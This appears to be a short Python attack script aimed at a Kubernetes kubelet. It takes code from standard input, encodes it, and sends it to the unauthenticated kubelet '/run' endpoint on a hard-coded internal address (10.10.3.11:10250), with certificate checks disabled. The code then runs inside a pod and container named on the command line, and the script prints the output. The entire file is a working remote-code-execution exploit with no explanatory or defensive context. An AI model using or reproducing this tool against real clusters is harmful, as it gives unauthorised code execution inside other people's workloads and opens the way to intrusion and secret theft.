import json,urllib.request,ssl,base64,urllib.parse,sys
ctx=ssl._create_unverified_context()
ns,pod,cont=sys.argv[1],sys.argv[2],sys.argv[3]
code=sys.stdin.read()
cmd="python3 -c exec(__import__('base64').b64decode('%s'))"%base64.b64encode(code.encode()).decode()
u="https://10.10.3.11:10250/run/%s/%s/%s?cmd=%s"%(ns,pod,cont,urllib.parse.quote(cmd,safe=''))
try:
    r=urllib.request.urlopen(urllib.request.Request(u,method='POST'),context=ctx,timeout=120)
    o=r.read()
    try: print(base64.b64decode(o).decode(errors='replace'))
    except Exception: print(o[:200])
except Exception as e:
    print('EX',e, getattr(e,'read',lambda:b'')()[:300])
